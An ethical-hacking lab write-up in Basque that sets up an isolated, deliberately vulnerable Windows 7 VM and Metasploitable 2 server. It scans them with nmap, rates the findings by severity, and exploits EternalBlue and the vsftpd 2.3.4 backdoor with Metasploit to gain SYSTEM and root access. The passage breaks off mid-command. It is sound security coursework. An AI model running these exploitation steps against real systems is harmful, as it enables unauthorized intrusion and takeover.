---
layout: page
title: "Hacking etikoa"
---
# HACK: IE2 - Makina Zaurgarriaren Prestaketa, Ustiapena eta Ahultasun Auditoria

Dokumentu honetan **HACK: IE2** praktikarako prestatu dugun makina zaurgarriaren konfigurazio guztia, sare-isolamendua, aktibatutako zerbitzuak, Kali Linuxetik egindako erasoa eta sare lokaleko (LAN) zerbitzariei egindako **Kutxa Zuria (White Box)** ahultasun-auditoria eta pentesting probak pausoz pauso jasotzen dira.

---

## 1. Ingurunearen Laburpena eta Parametroak

Lehenik eta behin, praktikan erabili ditugun makinen datu tekniko nagusiak laburbildu ditugu taula honetan:

| Parametroa | Konfigurazioa |
| :--- | :--- |
| **Makina Biktima (Zaurgarria)** | Windows 7 Home Basic (Build 7601, Service Pack 1) x64 (`WINDOWS7`) |
| **Enpresako Zerbitzaria** | Metasploitable 2 - Linux 2.6.X (`192.168.56.20`) |
| **Makina Erasotzailea / Auditorea** | Kali Linux (`192.168.56.10`) |
| **Sare Konexioa** | VirtualBox - **Barne-sarea (`intnet`)** |
| **Biktimaren IPa (Windows 7)** | `192.168.56.30` / Maskara: `255.255.255.0` / Atebiderik gabe |
| **Suebakia (Firewall - Win7)** | Desaktibatuta sare pribatu eta publikoan |
| **Zerbitzu Aktiboak (Win7)** | • **80/TCP (HTTP):** Microsoft IIS httpd 7.5<br>• **445/TCP (SMB):** Microsoft Windows 7 - 10 `microsoft-ds` (SMBv1) |
| **Ahultasun Nagusiak (Win7)** | • **MS17-010 (CVE-2017-0143 / EternalBlue):** Urruneko kode-exekuzioa SMBv1 protokoloan<br>• **Informazio-zabalkundea (IIS 7.5):** HTTP 404.4 errore-mezuek barne-bide fisikoak (`C:\inetpub\wwwroot`) erakusten dituzte |

---

## 2. Sare Konfigurazioa eta Isolamendua (Windows 7)

### 1. urratsa: VirtualBox sare-egokitzailea konfiguratu
Makina birtualak kanpora (Internetera) irteerarik ez izateko, baina sare lokalean (LAN) ikusteko, VirtualBoxen sartu gara eta Windows 7 makinaren sare-egokitzailea **Barne-sarea (`intnet`)** moduan jarri dugu (Kali Linux eta Metasploitable 2 makinetan bezala):

![1. captura - VirtualBox Sare Konfigurazioa](./img/HACKING2-7.png)

### 2. urratsa: IP estatikoa jarri eta kanpoko irteerarik ez dagoela egiaztatu
Windows 7 barruan IP finkoa jarri diogu (`192.168.56.30`) eta **atebide lehenetsia (Default Gateway) hutsik** utzi dugu. `cmd` irekita `ipconfig` exekutatu dugu IPa ondo dagoela ikusteko, eta `ping 8.8.8.8` eginda paketeen % 100 galtzen dela frogatu dugu (kanpora ezin da atera):

![2. captura - IP Konfigurazioa eta Ping Egiaztapena](./img/HACKING2-6.png)

*(Oharra: Kali Linuxetik ping egitean Windows 7k erantzuteko, Windowsen Suebakia desaktibatu dugu).*

---

## 3. Zerbitzuak eta Ahultasunak Prestatzen (Windows 7)

### 3. urratsa: Web Zerbitzaria aktibatu (IIS 7.5 - 80/TCP portua)
Kontrol Paneletik (*Windowsen eginbideak aktibatu edo desaktibatu*) **Internet Information Services (IIS)** instalatu dugu. Nabigatzailetik `http://localhost/` sartzean **HTTP 404.4** errore-mezu xehatua erakusten du, zerbitzariaren bertsioa eta barne-bide fisikoa (`C:\inetpub\wwwroot`) agerian utziz (*Information Disclosure*):

![3. captura - IIS 7.5 Errore Xehatua](./img/HACKING2-8.png)

### 4. urratsa: Fitxategiak partekatzeko zerbitzua (SMBv1 - 445/TCP portua)
Sare eta Partekatze Zentroan fitxategiak eta inprimagailuak partekatzeko aukera aktibatu dugu. Horrela `445/TCP` portua irekita geratzen da **SMBv1** protokoloarekin, eta adabakirik ez duenez, **MS17-010 (EternalBlue)** ahultasuna du.

---

## 4. Windows 7 Makina Zaurgarriaren Ustiapena (Kali Linuxetik)

### 5. urratsa: Portuen eta zerbitzuen eskaneoa (`nmap -sV`)
Kali Linuxetik (`192.168.56.10`) `nmap -sV -p 80,445 --script smb-vuln-ms17-010 192.168.56.30` exekutatu dugu. Bi portuak (`80/tcp` eta `445/tcp`) irekita daudela eta `ms17-010` ahultasuna daukala ikusten da:

![4. captura - Nmap Zerbitzuen Eskaneoa](./img/HACKING2-2_2.png)

### 6. urratsa: MS17-010 ahultasunaren egiaztapen zehatza
`nmap -p 445 --script smb-vuln-ms17-010 192.168.56.30` komandoarekin ahultasunaren xehetasunak atera ditugu: `CVE-2017-0143` eta arrisku-maila altua (`Risk factor: HIGH`):

![5. captura - Nmap MS17-010 Egiaztapena](./img/HACKING2-1_2.png)

### 7. urratsa: Metasploit Framework abiarazi
Ahultasuna baieztatuta, terminalean `msfconsole` komandoa exekutatu dugu Metasploit irekitzeko:

![6. captura - Metasploit Hasiera](./img/HACKING2-3_2.png)

### 8. urratsa: EternalBlue exploit-a konfiguratu eta jaurti
`exploit/windows/smb/ms17_010_eternalblue` modulua hautatu dugu, biktimaren (`RHOSTS 192.168.56.30`) eta erasotzailearen (`LHOST 192.168.56.10`) IPak jarri ditugu eta `exploit` exekutatu dugu:

![7. captura - Metasploit Exploit Konfigurazioa](./img/HACKING2-4_2.png)

### 9. urratsa: Sistemaren kontrol osoa (`Meterpreter`)
Exploit-a ondo atera ondoren (`WIN`), **Meterpreter** saioa ireki zaigu. Barruan `getuid` eta `sysinfo` exekutatu ditugu, eta Windows 7 makinan pribilegio gorenekin (`NT AUTHORITY\SYSTEM`) sartu garela frogatu dugu:

![8. captura - Meterpreter Saioa eta Kontrol Osoa](./img/HACKING2-5_2.png)

---

## 5. Ahultasun Auditoria (Kutxa Zuria / White Box)

Atal honetan gure sare lokaleko (LAN) zerbitzariari (**Metasploitable 2**) eta prestatutako makina zaurgarriari (**Windows 7**) ahultasun-auditoria bat egin diegu, **Kutxa Zuria (White Box)** metodologiari jarraituz.

### 5.1. 1. Fasea: Auditoretzaren helburuak eta mugak

#### Auditoretzaren helburuak
* **Ikuspegi orokorra:** Sare lokalean dauden makinen segurtasun-egoera ebaluatzea, irekita dauden portuak, aktibo dauden zerbitzuak eta horien bertsio zaurgarriak identifikatuz.
* **Kutxa Zuria (White Box) ikuspegia:** Auditoretza egin aurretik sarearen topologia, IP helbideak, sistema eragileak eta konfiguratutako zerbitzuak ezagutzen ditugu, azterketa sakonagoa eta zehatzagoa egiteko.
* **Sailkapena eta konponbidea:** Detektatutako ahultasun guztiak larritasun-mailaren arabera sailkatzea (Kritikoa, Altua, Ertaina, Baxua) eta horiek ixteko neurriak proposatzea.

#### Ebaluatuko diren sistemak, aplikazioak eta sare-segmentua (Mugak)
* **Sare-segmentua:** VirtualBox-eko barne-sarea (`intnet`), `192.168.56.0/24` azpisarean. Ez da kanpoko sarera (Internetera) inolako eskaerarik egingo.
* **Ebaluatuko diren sistemak:**
  1. **Enpresako zerbitzaria (`Metasploitable 2` - Linux 2.6.X):** IPa `192.168.56.20`. Bertan martxan dauden sare-zerbitzu eta aplikazio guztiak aztertuko dira (FTP, SSH, Telnet, HTTP/Apache, Samba, MySQL, PostgreSQL, VNC, etab.).
  2. **Makina zaurgarria (`Windows 7`):** IPa `192.168.56.30`. Aktibatuta dituen zerbitzuak (SMBv1, RPC eta IIS 7.5 web zerbitzaria) ebaluatuko dira.
  3. *(Salbuespena)*: **Kali Linux (`192.168.56.10`)** makina auditoretza egiteko tresna gisa erabiliko da, beraz, ez da helburu gisa eskaneatuko.
* **Mugak:** Ez da zerbitzu-ukatze erasorik (DoS/DDoS) egingo zerbitzariak ez blokeatzeko, eta ez da sistemetako daturik ezabatuko edo aldatuko.

---

### 5.2. 2. Fasea: Informazio bilketa (LAN osoko azterketa)

Lehenik, `nmap -sn 192.168.56.0/24` komandoaren bidez sare lokalean aktibo dauden ekipo guztiak detektatu ditugu (3 ekipo guztira: `192.168.56.10`, `192.168.56.20` eta `192.168.56.30`):

![9. captura - Sareko ekipo aktiboen bilaketa](./img/HACKING2-9.png)

Ondoren, `sudo nmap -sV -O 192.168.56.20 192.168.56.30` exekutatu dugu bi makinetako sistema eragilea, irekitako portuak eta zerbitzuen bertsio zehatzak ateratzeko:

* **Metasploitable 2 (`192.168.56.20`):** 23 portu irekita aurkitu ditugu, besteak beste `vsftpd 2.3.4` (21), `OpenSSH 4.7p1` (22), `Telnet` (23), `Apache httpd 2.2.8` (80), `Samba 3.X` (139/445), `Metasploitable root shell` (1524), `MySQL 5.0.51a` (3306) eta `VNC` (5900).

![10. captura - Metasploitable 2 zerbitzu eta bertsioak](./img/HACKING2-10.png)

* **Windows 7 (`192.168.56.30`):** `Microsoft IIS httpd 7.5` (80), `msrpc` (135 eta 49152-49157), `netbios-ssn` (139) eta `microsoft-ds` (445) irekita agertzen dira.

![11. captura - Windows 7 zerbitzu eta bertsioak](./img/HACKING2-11.png)

---

### 5.3. 3. Fasea: Larritasunaren araberako Analisia eta Sailkapena

Informazioa bildu ondoren, `nmap -sV --script vuln 192.168.56.20 192.168.56.30` komandoa pasatu diegu bi makinei ahultasun ezagunak (CVEak) detektatzeko.

* **Metasploitable 2 (`192.168.56.20`) ahultasunen emaitza:**

![12. captura - Metasploitable 2 ahultasunen analisia](./img/HACKING2-12.png)

* **Windows 7 (`192.168.56.30`) ahultasunen emaitza:**

![13. captura - Windows 7 ahultasunen analisia](./img/HACKING2-13.png)

#### Detektatutako ahultasunen sailkapena (Larritasunaren arabera)

| Larritasuna | Makina / IPa | Zerbitzua / Portua | Ahultasuna eta CVEa | Deskribapena eta Inpaktua |
| :--- | :--- | :--- | :--- | :--- |
| **KRITIKOA** | Metasploitable 2 (`192.168.56.20`) | `bindshell` (1524/TCP) | Irekitako *Root Shell* atzeko atea | Zuzenean `root` pribilegioekin komandoak exekutatzeko aukera ematen du autentifikaziorik gabe. |
| **KRITIKOA** | Metasploitable 2 (`192.168.56.20`) | `vsftpd 2.3.4` (21/TCP) | **CVE-2011-2523** (*vsFTPd Backdoor*) | FTP zerbitzuak atzeko ate bat dauka eta urruneko kode-exekuzioa (`uid=0 root`) ahalbidetzen du. |
| **ALTUA** | Windows 7 (`192.168.56.30`) | `SMBv1` (445/TCP) | **MS17-010 / CVE-2017-0143** (*EternalBlue*) | Urruneko kode-exekuzioa (`NT AUTHORITY\SYSTEM`) SMBv1 protokoloaren bidez. |
| **ERTAINA** | Metasploitable 2 (`192.168.56.20`) | `Telnet` (23/TCP) / `VNC` (5900/TCP) | Zifratu gabeko protokoloak / Pasahitz ahulak | Sareko trafikoa testu lauan bidaltzen da (*sniffing* arriskua) eta sarbide-kredentzial ahulak dituzte. |
| **ERTAINA** | Metasploitable 2 (`192.168.56.20`) | `SSL/TLS` (25/TCP) | **CVE-2014-3566** (*SSL POODLE*) eta *Anonymous Diffie-Hellman* | SSLv3 protokolo zaharkitua erabiltzen du, *Man-in-the-Middle (MitM)* erasoak ahalbidetuz. |
| **BAXUA** | Windows 7 (`192.168.56.30`) | `IIS 7.5` (80/TCP) | Informazio-zabalkundea (*Information Disclosure*) | HTTP goiburuek (`Microsoft-IIS/7.5`) eta errore-mezuek zerbitzariaren bertsioa eta karpeta-bideak erakusten dituzte. |

---

## 6. Pentesting Auditoria: Ustiapena eta Post-ustiapena

Atal honetan pentesting auditoria baten bi fase kritiko burutu ditugu bai prestatutako makina zaurgarrian (**Windows 7**) bai enpresako zerbitzarian (**Metasploitable 2**):

* **Ustiapena (Exploitation):** Aurretik detektatutako ahultasun bat baliatzea sisteman baimenik gabe sartzeko edo urruneko kodea exekutatzeko.
* **Post-ustiapena (Post-exploitation):** Behin sistemaren barruan sartuta egiten diren ekintzak dira; hala nola, lortutako pribilegioak egiaztatzea (`SYSTEM` edo `root`), informazio sentikorra edo pasahitzen hash-ak ateratzea, sistema aztertzea edo sareko beste ekipo batzuetara salto egitea.

---

### 6.1. Makina Zaurgarriaren Ustiapena eta Post-ustiapena (`Windows 7 - 192.168.56.30`)

4. atalean ikusi bezala, **EternalBlue (`MS17-010`)** ahultasuna ustiatu genuen Metasploit bidez (`exploit/windows/smb/ms17_010_eternalblue`), **Meterpreter** saio bat lortuz (`HACKING2-4_2.jpg`).

#### Post-ustiapen frogak (Windows 7)
Behin makina barruan sartuta, post-ustiapen ekintzak burutu ditugu (`HACKING2-5_2.png`):
1. **`getuid`:** Sistemaren kontrol osoa eta pribilegio gorenak (`NT AUTHORITY\SYSTEM`) lortu ditugula egiaztatu dugu.
2. **`sysinfo`:** Biktimaren sistema eragilearen datuak, arkitektura (`x64`) eta domeinu/lan-taldea (`WORKGROUP`) atera ditugu, edozein sistemako fitxategi edo erabiltzaile-kontu atzitzeko gaitasuna frogatuz.

---

### 6.2. Enpresako Zerbitzariaren Ustiapena eta Post-ustiapena (`Metasploitable 2 - 192.168.56.20`)

Ahultasun-auditorian `vsftpd 2.3.4` zerbitzuak atzeko ate kritiko bat (**CVE-2011-2523**) zuela detektatu genuen. Ahultasun hori ustiatu dugu Metasploit Framework erabiliz:

#### Ustiapena (`exploit/unix/ftp/vsftpd_234_backdoor`)
Kali Linuxetik ondorengo parametroak konfiguratu eta exploit-a jaurti dugu:
```bash
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.20
set LHOST 192.168.56.10
exploit
